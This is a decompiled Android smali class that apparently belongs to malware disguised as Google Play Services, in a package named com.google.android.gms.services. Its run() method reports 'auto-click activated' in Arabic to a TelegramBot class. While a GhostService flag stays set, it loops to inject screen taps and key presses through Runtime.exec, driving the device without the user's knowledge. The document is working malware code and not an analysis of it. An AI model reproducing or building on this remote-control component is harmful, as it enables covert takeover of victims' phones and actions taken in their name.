.class Lcom/google/android/gms/services/Features$19;
.super Ljava/lang/Object;
.source "Features.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/Features;->startAutoClicker()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# direct methods
.method constructor <init>()V
    .locals 0

    .prologue
    .line 1377
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 2

    .prologue
    .line 1380
    const-string v0, "\ud83e\udd16\ud83d\udd25 *[ \u0627\u0644\u0646\u0642\u0631 \u0627\u0644\u062a\u0644\u0642\u0627\u0626\u064a ]* \u062a\u0645 \u062a\u0641\u0639\u064a\u0644 \u0627\u0644\u0646\u0642\u0631 \u0627\u0644\u062a\u0644\u0642\u0627\u0626\u064a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 1381
    :goto_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->autoClickerActive:Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-virtual {v0}, Ljava/util/concurrent/atomic/AtomicBoolean;->get()Z

    move-result v0

    if-nez v0, :cond_0

    .line 1393
    return-void

    .line 1383
    :cond_0
    :try_start_0
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;

    move-result-object v0

    const-string v1, "input tap 540 1200"

    invoke-virtual {v0, v1}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;

    .line 1384
    const-wide/16 v0, 0x1f4

    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V

    .line 1385
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;

    move-result-object v0

    const-string v1, "input tap 540 1500"

    invoke-virtual {v0, v1}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;

    .line 1386
    const-wide/16 v0, 0x1f4

    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V

    .line 1387
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;

    move-result-object v0

    const-string v1, "input keyevent 22"

    invoke-virtual {v0, v1}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;

    .line 1388
    const-wide/16 v0, 0xc8

    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V

    .line 1389
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;

    move-result-object v0

    const-string v1, "input keyevent 66"

    invoke-virtual {v0, v1}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;

    .line 1390
    const-wide/16 v0, 0x3e8

    invoke-static {v0, v1}, Ljava/lang/Thread;->sleep(J)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    :catch_0
    move-exception v0

    goto :goto_0
.end method
